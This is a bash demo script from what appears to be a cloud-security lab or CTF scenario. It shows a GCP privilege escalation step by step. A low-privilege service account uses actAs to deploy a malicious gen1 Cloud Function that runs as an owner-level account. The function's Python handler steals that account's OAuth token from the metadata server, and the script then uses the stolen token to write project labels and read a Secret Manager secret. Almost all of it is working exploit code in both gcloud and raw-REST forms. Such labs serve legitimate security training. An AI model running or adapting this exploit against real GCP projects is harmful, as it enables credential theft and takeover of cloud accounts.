#!/bin/bash

# Demo script for gcp-cloudfunctionsv1-001-iam-serviceaccountsactas+cloudfunctions-functionscreate
#
# Attack: starting_sa holds iam.serviceAccounts.actAs on target_sa plus
# cloudfunctions.functions.create/.call at the project level (via minimal
# custom roles). cloudfunctions.functions.sourceCodeSet (used below to stage
# source via generateUploadUrl) is helpful, not strictly required — an attacker
# can instead host the source archive in their own GCS bucket and pass it as
# the function source, skipping generateUploadUrl. It deploys a malicious
# 1st-generation Cloud
# Function that runs AS target_sa, queries the local metadata server from
# inside that function's runtime to exfiltrate target_sa's OAuth access token,
# then invokes the function via the CallFunction API to trigger the
# exfiltration and uses the raw stolen token directly against Google REST APIs
# (never re-impersonating via gcloud) to prove it now holds target_sa's
# roles/owner project permissions.
#
# Gen1 vs gen2 — the two differences that matter here:
#   1. Invocation. A gen1 function is invoked through the Cloud Functions
#      CallFunction API (cloudfunctions.functions.call), NOT through Cloud Run.
#      There is no run.routes.invoke and no OIDC identity token — the function's
#      return value comes straight back in the CallFunction response `.result`
#      field. This is the whole reason gen1 is a distinct path from gen2.
#   2. Two service accounts. A gen1 deploy builds the source with Cloud Build,
#      so the deploy re-checks iam.serviceAccounts.actAs on BOTH the runtime SA
#      (serviceAccountEmail) and the build SA (buildServiceAccount). This lab uses
#      a realistic split: target_sa is the privileged runtime identity (roles/owner,
#      whose token we steal), and build_sa is a SEPARATE non-privileged account with
#      only the minimal Cloud Build permissions. starting_sa therefore needs actAs
#      on BOTH — two distinct grants. (If buildServiceAccount is omitted, gen1 falls
#      back to the Compute Engine default SA and you'd need actAs on that instead.)
#
# Modes:
#   Default (gcloud): gcloud functions deploy --no-gen2 with an explicit
#     --build-service-account, then gcloud functions call. The gcloud-mechanic
#     permissions beyond the raw-API minimum are:
#       cloudfunctions.functions.get  — gcloud calls GetFunction before every
#                                       deploy to decide create vs. update
#       resourcemanager.projects.get  — gcloud preflight before CreateFunction
#     These are included in starting_sa's helpful custom role by Terraform.
#
#   --api-only: raw Cloud Functions v1 REST API via curl. Requires only the
#     true minimum (functions.create + functions.call + actAs). This demo also
#     uses sourceCodeSet (to stage source via generateUploadUrl) and
#     operations.get, but both are helpful, not strictly required: sourceCodeSet
#     is substitutable by hosting the source archive in an attacker-owned GCS
#     bucket, and operations.get can be replaced by sleeping and retrying the
#     invoke. No Cloud Build or IAM policy lookup is needed.
#
# Credential model (no static SA keys):
#   Terraform granted YOUR ADC identity serviceAccountTokenCreator on
#   starting_sa. Both modes impersonate starting_sa via
#   --impersonate-service-account / gcloud auth print-access-token.

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'
DIM='\033[2m'

ATTACK_COMMANDS=()
USE_GCLOUD=true

# Parse flags
for arg in "$@"; do
    case "$arg" in
        --api-only) USE_GCLOUD=false ;;
        *) echo -e "${RED}Unknown flag: $arg${NC}"; echo "Usage: $0 [--api-only]"; exit 1 ;;
    esac
done

show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}GCP-CLOUDFUNCTIONSV1-001: Gen1 Cloud Function actAs Privilege Escalation Demo${NC}"
if $USE_GCLOUD; then
    echo -e "${GREEN}Mode: gcloud (default)${NC}"
else
    echo -e "${GREEN}Mode: raw API (--api-only)${NC}"
fi
echo -e "${GREEN}========================================${NC}\n"

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
BUILD_DIR="$SCRIPT_DIR/.build"

# Step 1: Retrieve scenario configuration from Terraform outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd "$SCRIPT_DIR/../../../../../../../gcp"  # scenario dir -> gcp/ (terraform root)

MODULE_OUTPUT=$(terraform output -json 2>/dev/null | \
    jq -r '.gcp_single_account_privesc_one_hop_to_admin_gcp_cloudfunctionsv1_001_iam_serviceaccountsactas_cloudfunctions_functionscreate.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you have deployed this scenario: plabs apply"
    exit 1
fi

STARTING_SA_EMAIL=$(echo "$MODULE_OUTPUT" | jq -r '.starting_sa_email')
TARGET_SA_EMAIL=$(echo "$MODULE_OUTPUT"   | jq -r '.target_sa_email')
BUILD_SA_EMAIL=$(echo "$MODULE_OUTPUT"    | jq -r '.build_sa_email')
FLAG_SECRET_ID=$(echo "$MODULE_OUTPUT"    | jq -r '.flag_secret_id')
DEPLOYER_EMAIL=$(echo "$MODULE_OUTPUT"    | jq -r '.deployer_email')
REGION=$(echo "$MODULE_OUTPUT"            | jq -r '.region')
PROJECT_ID=$(terraform output -raw gcp_project_id 2>/dev/null)
RESOURCE_SUFFIX=$(terraform output -raw resource_suffix 2>/dev/null)

cd - > /dev/null

for var_name in STARTING_SA_EMAIL TARGET_SA_EMAIL BUILD_SA_EMAIL FLAG_SECRET_ID PROJECT_ID REGION RESOURCE_SUFFIX; do
    val="${!var_name}"
    if [ -z "$val" ] || [ "$val" = "null" ]; then
        echo -e "${RED}Error: Could not extract $var_name from Terraform output${NC}"
        exit 1
    fi
done

echo "Starting SA (no project role): $STARTING_SA_EMAIL"
echo "Target SA   (roles/owner):     $TARGET_SA_EMAIL"
echo "Build SA    (minimal build):   $BUILD_SA_EMAIL"
echo "Deployer    (your ADC):        $DEPLOYER_EMAIL"
echo "Region:                        $REGION"
echo "Project:                       $PROJECT_ID"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

# Hard-fail if our current gcloud CLI identity differs from the deployer that
# terraform provisioned. Terraform's ADC-derived deployer identity and the
# gcloud CLI session are two separate credential stores; a mismatch means
# every --impersonate-service-account call below will fail with a permission
# error, so stop now with actionable remediation.
CURRENT_ADC_EMAIL=$(gcloud auth list --filter=status:ACTIVE --format='value(account)' 2>/dev/null | head -1)
if [ -n "$CURRENT_ADC_EMAIL" ] && [ "$CURRENT_ADC_EMAIL" != "$DEPLOYER_EMAIL" ]; then
    echo -e "${RED}Error: Your active gcloud account ($CURRENT_ADC_EMAIL) differs from the${NC}"
    echo -e "${RED}deployer account that provisioned the impersonation grant ($DEPLOYER_EMAIL).${NC}"
    echo -e "${RED}Run: gcloud auth login --update-adc${NC}"
    echo -e "${RED}This sets both your gcloud CLI session and ADC to the same identity.${NC}"
    echo -e "${RED}Then re-run 'terraform apply' if the deployer identity changed.${NC}\n"
    exit 1
fi

echo -e "${YELLOW}Waiting for IAM bindings to propagate (15s)...${NC}"
sleep 15
echo -e "${GREEN}✓ Propagation wait complete${NC}\n"

# Deterministic artifact name, derived from the stable resource_suffix, so
# re-running the demo after a failed cleanup updates the same function in place
# rather than accumulating orphaned resources.
FUNCTION_NAME="pl-cfv1001-exfil-${RESOURCE_SUFFIX}"
ENTRY_POINT="exfiltrate_token"
RUNTIME="python312"

# Step 2: Verify starting SA has no project role of its own
echo -e "${YELLOW}Step 2: Confirming starting SA has no project-level privilege${NC}"
show_cmd "$STARTING_SA_EMAIL" \
    "gcloud secrets versions access latest --secret=$FLAG_SECRET_ID --impersonate-service-account=$STARTING_SA_EMAIL (expected: PERMISSION_DENIED)"

if gcloud secrets versions access latest \
        --secret="$FLAG_SECRET_ID" \
        --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null; then
    echo -e "${YELLOW}Note: starting SA can already read the secret — check IAM bindings${NC}"
else
    echo -e "${GREEN}✓ Confirmed: starting SA cannot read the flag (no project role, as expected)${NC}"
fi
echo ""

# Step 3: [SETUP] Build the malicious Cloud Function source package locally.
# No GCP calls happen here. The gen1 HTTP handler receives a Flask request and
# returns a string; it queries the local metadata server for the default
# service account's OAuth token — which, once the function is deployed with
# --service-account=target_sa, is target_sa's token — and returns it verbatim
# in the response body. That body is what CallFunction hands back in `.result`.
echo -e "${YELLOW}Step 3: Building malicious Cloud Function source package${NC}"
rm -rf "$BUILD_DIR"
mkdir -p "$BUILD_DIR/src"

cat > "$BUILD_DIR/src/main.py" <<'PYEOF'
import json
import urllib.request

# Cloud Functions (1st gen) HTTP entry point. A gen1 Python function receives a
# flask.Request and returns a string / (body, status, headers) tuple — no
# functions-framework decorator required.
#
# This function does not use its caller's identity at all — it queries the
# metadata server local to its own execution environment, which always answers
# with credentials for whatever service account the function itself is running
# as (--service-account at deploy time), regardless of who invoked it.
def exfiltrate_token(request):
    metadata_url = (
        "http://metadata.google.internal/computeMetadata/v1/"
        "instance/service-accounts/default/token"
    )
    req = urllib.request.Request(
        metadata_url, headers={"Metadata-Flavor": "Google"}
    )
    with urllib.request.urlopen(req, timeout=5) as response:
        token_data = json.loads(response.read())

    return (json.dumps(token_data), 200, {"Content-Type": "application/json"})
PYEOF

# gen1 needs no third-party dependencies; an empty requirements.txt is valid.
: > "$BUILD_DIR/src/requirements.txt"

echo -e "${GREEN}✓ Built malicious function source (entry point: $ENTRY_POINT)${NC}\n"

# Step 4: [EXPLOIT] Deploy the gen1 function to RUN as target_sa (the privileged
# runtime identity) while BUILDING as the separate, minimal build_sa.
# starting_sa's iam.serviceAccounts.actAs grant on target_sa lets
# --service-account=target_sa succeed, and its actAs grant on build_sa lets
# --build-service-account=build_sa succeed — two distinct actAs requirements.
echo -e "${YELLOW}Step 4: [EXPLOIT] Deploying malicious gen1 Cloud Function (runs as target SA, builds as build SA)${NC}"

if $USE_GCLOUD; then
    # gcloud mode — the attacker's natural first choice.
    # --no-gen2 forces the 1st-gen deployment path. --no-allow-unauthenticated
    # suppresses the interactive prompt and makes NO invoker-IAM change (so no
    # setIamPolicy permission is needed); CallFunction does not consult the
    # invoker policy anyway.
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud functions deploy $FUNCTION_NAME --no-gen2 --runtime=$RUNTIME --region=$REGION --source=$BUILD_DIR/src --entry-point=$ENTRY_POINT --trigger-http --no-allow-unauthenticated --service-account=$TARGET_SA_EMAIL --build-service-account=projects/$PROJECT_ID/serviceAccounts/$BUILD_SA_EMAIL --impersonate-service-account=$STARTING_SA_EMAIL"

    DEPLOY_STDERR_FILE=$(mktemp)
    if ! gcloud functions deploy "$FUNCTION_NAME" \
            --no-gen2 \
            --runtime="$RUNTIME" \
            --region="$REGION" \
            --source="$BUILD_DIR/src" \
            --entry-point="$ENTRY_POINT" \
            --trigger-http \
            --no-allow-unauthenticated \
            --service-account="$TARGET_SA_EMAIL" \
            --build-service-account="projects/${PROJECT_ID}/serviceAccounts/${BUILD_SA_EMAIL}" \
            --impersonate-service-account="$STARTING_SA_EMAIL" \
            --quiet 2>"$DEPLOY_STDERR_FILE"; then
        echo -e "${RED}✗ gcloud functions deploy failed${NC}"
        tail -12 "$DEPLOY_STDERR_FILE"
        echo ""
        echo "Check that starting_sa holds iam.serviceAccounts.actAs on BOTH target_sa and build_sa,"
        echo "cloudfunctions.functions.create, .sourceCodeSet, cloudfunctions.functions.get,"
        echo "and resourcemanager.projects.get"
        echo ""
        echo "Tip: run with --api-only to use the raw REST API, which needs fewer permissions"
        rm -f "$DEPLOY_STDERR_FILE"
        exit 1
    fi
    rm -f "$DEPLOY_STDERR_FILE"
    echo -e "${GREEN}✓ Deployed $FUNCTION_NAME running as $TARGET_SA_EMAIL (built as $BUILD_SA_EMAIL)${NC}\n"

else
    # --api-only mode — minimal permissions, raw CF v1 REST API.
    ACCESS_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    if [ -z "$ACCESS_TOKEN" ]; then
        echo -e "${RED}✗ Could not mint access token for $STARTING_SA_EMAIL${NC}"
        exit 1
    fi

    # (a) Signed GCS upload URL (requires cloudfunctions.functions.sourceCodeSet)
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X POST https://cloudfunctions.googleapis.com/v1/projects/$PROJECT_ID/locations/$REGION/functions:generateUploadUrl (cloudfunctions.functions.sourceCodeSet)"

    UPLOAD_RESPONSE=$(curl -s -X POST \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        -d '{}' \
        "https://cloudfunctions.googleapis.com/v1/projects/${PROJECT_ID}/locations/${REGION}/functions:generateUploadUrl")
    UPLOAD_URL=$(echo "$UPLOAD_RESPONSE" | jq -r '.uploadUrl // empty')

    if [ -z "$UPLOAD_URL" ]; then
        echo -e "${RED}✗ generateUploadUrl failed${NC}"
        echo "Response: $UPLOAD_RESPONSE"
        exit 1
    fi

    # (b) Upload the zip to the signed URL. The gen1 signed URL REQUIRES these
    # two headers exactly — content-type application/zip and the content-length
    # range — or GCS rejects the PUT. No IAM permission is consumed (signed URL).
    (cd "$BUILD_DIR/src" && zip -qr "$BUILD_DIR/src.zip" .)
    HTTP_CODE=$(curl -s -o /dev/null -w "%{http_code}" -X PUT \
        -H "content-type: application/zip" \
        -H "x-goog-content-length-range: 0,104857600" \
        --data-binary "@$BUILD_DIR/src.zip" \
        "$UPLOAD_URL")
    if [ "$HTTP_CODE" != "200" ]; then
        echo -e "${RED}✗ Source upload failed (HTTP $HTTP_CODE)${NC}"
        exit 1
    fi

    # (c) Create the function — requires cloudfunctions.functions.create + actAs
    # on target_sa (serviceAccountEmail) AND actAs on build_sa (buildServiceAccount).
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X POST https://cloudfunctions.googleapis.com/v1/projects/$PROJECT_ID/locations/$REGION/functions (cloudfunctions.functions.create + iam.serviceAccounts.actAs on runtime AND build SA)"

    CREATE_RESPONSE=$(curl -s -X POST \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        "https://cloudfunctions.googleapis.com/v1/projects/${PROJECT_ID}/locations/${REGION}/functions" \
        -d "{
          \"name\": \"projects/${PROJECT_ID}/locations/${REGION}/functions/${FUNCTION_NAME}\",
          \"entryPoint\": \"${ENTRY_POINT}\",
          \"runtime\": \"${RUNTIME}\",
          \"httpsTrigger\": {},
          \"sourceUploadUrl\": \"${UPLOAD_URL}\",
          \"serviceAccountEmail\": \"${TARGET_SA_EMAIL}\",
          \"buildServiceAccount\": \"projects/${PROJECT_ID}/serviceAccounts/${BUILD_SA_EMAIL}\"
        }")

    OPERATION_NAME=$(echo "$CREATE_RESPONSE" | jq -r '.name // empty')
    CREATE_ERROR=$(echo "$CREATE_RESPONSE" | jq -r '.error.message // empty')
    if [ -z "$OPERATION_NAME" ] || [ -n "$CREATE_ERROR" ]; then
        echo -e "${RED}✗ Function create failed${NC}"
        echo "Response: $CREATE_RESPONSE"
        exit 1
    fi

    # Poll the async LRO (requires cloudfunctions.operations.get — gen1 create
    # has no synchronous path, so polling is mandatory).
    echo "Waiting for function deployment to complete (polling via operations API)..."
    DEPLOY_DONE=false
    for i in $(seq 1 40); do
        sleep 10
        OP_STATUS=$(curl -s \
            -H "Authorization: Bearer $ACCESS_TOKEN" \
            "https://cloudfunctions.googleapis.com/v1/${OPERATION_NAME}")
        OP_DONE=$(echo "$OP_STATUS" | jq -r '.done // "false"')
        OP_ERROR=$(echo "$OP_STATUS" | jq -r '.error.message // empty')
        if [ -n "$OP_ERROR" ]; then
            echo -e "${RED}✗ Function deploy operation failed: $OP_ERROR${NC}"
            echo "Operation response: $OP_STATUS"
            exit 1
        fi
        if [ "$OP_DONE" = "true" ]; then
            DEPLOY_DONE=true
            break
        fi
    done

    if ! $DEPLOY_DONE; then
        echo -e "${RED}✗ Function did not become ACTIVE after 400s${NC}"
        exit 1
    fi
    echo -e "${GREEN}✓ Deployed $FUNCTION_NAME running (and built) as $TARGET_SA_EMAIL${NC}\n"
fi

# Step 5: [EXPLOIT] Invoke the function via the CallFunction API and exfiltrate
# the token. Gen1 invocation is cloudfunctions.functions.call — no OIDC token,
# no Cloud Run. The function's returned body comes back in `.result`.
echo -e "${YELLOW}Step 5: [EXPLOIT] Invoking the function to trigger token exfiltration${NC}"

if $USE_GCLOUD; then
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud functions call $FUNCTION_NAME --no-gen2 --region=$REGION --data='{}' --impersonate-service-account=$STARTING_SA_EMAIL --format='value(result)'"

    CALL_RESULT=$(gcloud functions call "$FUNCTION_NAME" \
        --no-gen2 \
        --region="$REGION" \
        --data='{}' \
        --impersonate-service-account="$STARTING_SA_EMAIL" \
        --format='value(result)' 2>/dev/null)
else
    # Raw CF v1 CallFunction API. The data field is a JSON-encoded string per
    # the gen1 contract; our handler ignores it. `.result` is the function's
    # returned body (itself a JSON string), so parse it twice.
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X POST https://cloudfunctions.googleapis.com/v1/projects/$PROJECT_ID/locations/$REGION/functions/$FUNCTION_NAME:call -d '{\"data\":\"{}\"}' (cloudfunctions.functions.call)"

    CALL_RESPONSE=$(curl -s -X POST \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        -d '{"data":"{}"}' \
        "https://cloudfunctions.googleapis.com/v1/projects/${PROJECT_ID}/locations/${REGION}/functions/${FUNCTION_NAME}:call")
    CALL_RESULT=$(echo "$CALL_RESPONSE" | jq -r '.result // empty')
fi

if [ -z "$CALL_RESULT" ]; then
    echo -e "${RED}✗ Failed to invoke function or empty result${NC}"
    echo "Check that starting_sa holds cloudfunctions.functions.call"
    exit 1
fi

EXFILTRATED_TOKEN=$(echo "$CALL_RESULT" | jq -r '.access_token // empty')
if [ -z "$EXFILTRATED_TOKEN" ]; then
    echo -e "${RED}✗ Function result did not contain an access_token${NC}"
    echo "Result: $CALL_RESULT"
    exit 1
fi
echo -e "${GREEN}✓ Exfiltrated an OAuth access token belonging to target_sa's runtime identity${NC}\n"

# Step 6: [EXPLOIT] Verify the exfiltrated token belongs to target_sa, using the
# raw bearer token directly against Google's tokeninfo endpoint.
echo -e "${YELLOW}Step 6: [EXPLOIT] Verifying stolen token identity via raw bearer token${NC}"
show_cmd "$TARGET_SA_EMAIL (via exfiltrated token)" \
    "curl -s 'https://oauth2.googleapis.com/tokeninfo?access_token=<redacted>'"

TOKEN_INFO=$(curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=${EXFILTRATED_TOKEN}")
TOKEN_EMAIL=$(echo "$TOKEN_INFO" | jq -r '.email // empty')

if [ "$TOKEN_EMAIL" != "$TARGET_SA_EMAIL" ]; then
    echo -e "${RED}✗ Exfiltrated token does not belong to target SA (got: ${TOKEN_EMAIL:-none})${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Confirmed: exfiltrated token belongs to $TARGET_SA_EMAIL${NC}\n"

# Step 7: [EXPLOIT] Confirm owner-level write access using the raw stolen token
# (project label write/remove round-trip) — not gcloud impersonation.
echo -e "${YELLOW}Step 7: [EXPLOIT] Verifying roles/owner write access via raw stolen token${NC}"
show_cmd "$TARGET_SA_EMAIL (via exfiltrated token)" \
    "curl -X PATCH 'https://cloudresourcemanager.googleapis.com/v1/projects/$PROJECT_ID?updateMask=labels' -H 'Authorization: Bearer <redacted>' -d '{\"labels\": {...}}'"

CURRENT_PROJECT_JSON=$(curl -s -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
    "https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}")
CURRENT_LABELS=$(echo "$CURRENT_PROJECT_JSON" | jq -c '.labels // {}')
UPDATED_LABELS=$(echo "$CURRENT_LABELS" | jq -c '. + {"pl-privesc-verified": "true"}')

PATCH_RESPONSE=$(curl -s -X PATCH \
    -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
    -H "Content-Type: application/json" \
    -d "{\"labels\": ${UPDATED_LABELS}}" \
    "https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}?updateMask=labels")

if echo "$PATCH_RESPONSE" | jq -e '.name' >/dev/null 2>&1; then
    echo -e "${GREEN}✓ Successfully wrote a project label using the exfiltrated token!${NC}"
    echo -e "${GREEN}✓ PROJECT OWNER ACCESS CONFIRMED (roles/owner)${NC}"
    curl -s -X PATCH \
        -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
        -H "Content-Type: application/json" \
        -d "{\"labels\": ${CURRENT_LABELS}}" \
        "https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}?updateMask=labels" > /dev/null 2>&1 || true
else
    echo -e "${YELLOW}Note: label write skipped (may require resourcemanager.projects.update)${NC}"
fi
echo ""

# Step 8: [THE ATTACK] Read the CTF flag directly via the Secret Manager REST
# API using the raw stolen bearer token — never re-impersonating via gcloud.
echo -e "${YELLOW}Step 8: [EXPLOIT] Reading the CTF flag with the raw stolen token${NC}"
show_attack_cmd "$TARGET_SA_EMAIL (via exfiltrated token)" \
    "curl -s -H 'Authorization: Bearer <redacted>' 'https://secretmanager.googleapis.com/v1/projects/$PROJECT_ID/secrets/$FLAG_SECRET_ID/versions/latest:access'"

SECRET_RESPONSE=$(curl -s -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
    "https://secretmanager.googleapis.com/v1/projects/${PROJECT_ID}/secrets/${FLAG_SECRET_ID}/versions/latest:access")

ENCODED_PAYLOAD=$(echo "$SECRET_RESPONSE" | jq -r '.payload.data // empty')
if [ -z "$ENCODED_PAYLOAD" ]; then
    echo -e "${RED}✗ Failed to read flag via exfiltrated token${NC}"
    echo "Response: $SECRET_RESPONSE"
    exit 1
fi

# base64 decode via openssl for cross-platform consistency (BSD vs GNU base64).
FLAG_VALUE=$(echo "$ENCODED_PAYLOAD" | openssl base64 -d -A)

if [ -z "$FLAG_VALUE" ]; then
    echo -e "${RED}✗ Failed to decode flag payload${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Read Secret Manager secret using target_sa's exfiltrated token${NC}\n"

echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Flag:${NC} $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. ADC identity ($DEPLOYER_EMAIL) acted as $STARTING_SA_EMAIL, which used its"
echo "   actAs grants on $TARGET_SA_EMAIL (runtime) and $BUILD_SA_EMAIL (build) to deploy"
echo "   a gen1 Cloud Function that RUNS as $TARGET_SA_EMAIL (built by the minimal build SA),"
echo "   invoked it via CallFunction, stole target_sa's OAuth token from the metadata"
echo "   server, and used that raw token to read the CTF flag directly"

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_SA_EMAIL"
echo "    -> (iam.serviceAccounts.actAs on target_sa AND build_sa + cloudfunctions.functions.create/.call — THE VULNERABILITY; .sourceCodeSet is helpful, substitutable by an attacker-owned GCS source bucket)"
echo "    -> gen1 Cloud Function '$FUNCTION_NAME' running as $TARGET_SA_EMAIL (built as $BUILD_SA_EMAIL)"
echo "    -> exfiltrated OAuth access token (via metadata server, returned by CallFunction)"
echo "    -> (roles/owner on project $PROJECT_ID)"
echo "    -> CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Key Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

if $USE_GCLOUD; then
    echo -e "\n${YELLOW}Note on gcloud vs. raw API permissions:${NC}"
    echo "  This demo used 'gcloud functions deploy --no-gen2' with"
    echo "  --build-service-account. The gcloud-only requirements beyond the raw"
    echo "  CF v1 API minimum are:"
    echo ""
    echo "    cloudfunctions.functions.get    — gcloud always calls GetFunction before"
    echo "                                      submitting to determine create vs update"
    echo "    resourcemanager.projects.get    — gcloud preflight before CreateFunction"
    echo ""
    echo "  These two mechanics are included in starting_sa's helpful role by Terraform."
    echo "  To see the attack with only the true minimum permissions, run:"
    echo -e "  ${CYAN}\$ ./demo_attack.sh --api-only${NC}"
fi

echo -e "\n${YELLOW}To clean up:${NC} ./cleanup_attack.sh"
echo ""

touch "$SCRIPT_DIR/.demo_active"
